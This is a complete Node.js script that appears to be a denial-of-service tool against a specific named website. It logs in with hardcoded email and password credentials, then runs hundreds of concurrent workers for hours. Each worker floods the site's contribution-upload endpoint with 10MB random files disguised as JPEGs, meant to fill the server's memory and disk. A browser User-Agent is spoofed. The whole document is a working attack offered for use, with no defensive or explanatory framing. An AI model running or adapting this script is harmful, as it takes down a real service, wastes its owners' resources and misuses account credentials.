#!/usr/bin/env node
// upload fill: POST /contributions 5x10MB proofFiles -> multer memoryStorage (RAM) + disk
// usage: node fill.mjs [-c conc] [-z dur]
import https from 'node:https';
import crypto from 'node:crypto';

const args = process.argv.slice(2);
let conc = 300;
let dur = 19800;
for (let i = 0; i < args.length; i++) {
  if (args[i] === '-c') conc = parseInt(args[++i], 10);
  else if (args[i] === '-z') dur = parseInt(args[++i], 10);
}

const EMAIL = 'hafidzserang3@bx.id';
const PASS = 'SerangDong2026!!';
let token = '';
let cookie = '';

function login() {
  return new Promise((resolve) => {
    const body = JSON.stringify({ email: EMAIL, password: PASS });
    const req = https.request({
      host: 'sampaimana.hallojanu.me', path: '/api/auth/login', method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body), 'User-Agent': 'Mozilla/5.0' },
    }, (res) => {
      let data = '';
      res.on('data', (c) => { data += c; });
      res.on('end', () => {
        try {
          const d = JSON.parse(data);
          if (d.data && d.data.accessToken) token = d.data.accessToken;
          const sc = res.headers['set-cookie'];
          if (sc) cookie = sc.map((c) => c.split(';')[0]).join('; ');
        } catch {}
        resolve();
      });
    });
    req.on('error', () => resolve());
    req.write(body);
    req.end();
  });
}

await login();
setInterval(login, 300000).unref();

const CASE_ID = '88620f78-583e-4c69-b4ad-b7c423da0b27';
const FILE_SIZE = 10 * 1024 * 1024;

function makeFile() {
  const buf = Buffer.alloc(FILE_SIZE);
  buf.write('\xff\xd8\xff\xe0', 0, 'binary');
  for (let i = 4; i < FILE_SIZE; i += 65536) {
    crypto.randomFillSync(buf, i, Math.min(65536, FILE_SIZE - i));
  }
  return buf;
}

const t0 = Date.now();
const deadline = t0 + dur * 1000;
let ok = 0, err = 0, bytes = 0;

setInterval(() => {
  const s = (Date.now() - t0) / 1000;
  console.log(`[${s.toFixed(0).padStart(5)}s] total=${ok + err} rps=${(ok / s).toFixed(1)} ok=${ok} err=${err} gb=${(bytes / 1073741824).toFixed(2)}`);
}, 5000).unref();

function one() {
  return new Promise((resolve) => {
    const boundary = '----bx' + crypto.randomBytes(16).toString('hex');
    const parts = [];
    parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="caseId"\r\n\r\n${CASE_ID}\r\n`));
    parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="description"\r\n\r\n${'x'.repeat(200)}\r\n`));
    for (let i = 0; i < 5; i++) {
      const f = makeFile();
      bytes += f.length;
      parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="proofFiles"; filename="bukti${i}.jpg"\r\nContent-Type: image/jpeg\r\n\r\n`));
      parts.push(f);
      parts.push(Buffer.from('\r\n'));
    }
    parts.push(Buffer.from(`--${boundary}--\r\n`));
    const body = Buffer.concat(parts);
    const req = https.request({
      host: 'sampaimana.hallojanu.me',
      path: '/api/contributions',
      method: 'POST',
      headers: {
        'Authorization': `Bearer ${token}`,
        ...(cookie ? { Cookie: cookie } : {}),
        'Content-Type': `multipart/form-data; boundary=${boundary}`,
        'Content-Length': body.length,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
        Connection: 'close',
      },
    }, (res) => {
      res.on('data', () => {});
      res.on('end', () => { ok++; resolve(); });
      res.on('error', () => { ok++; resolve(); });
    });
    req.on('error', () => { err++; resolve(); });
    req.write(body);
    req.end();
  });
}

async function worker() {
  while (Date.now() < deadline) await one();
}

console.log(`fill conc=${conc} dur=${dur}s`);
const ws = [];
for (let i = 0; i < conc; i++) ws.push(worker());
await Promise.allSettled(ws);
console.log(`done ok=${ok} err=${err}`);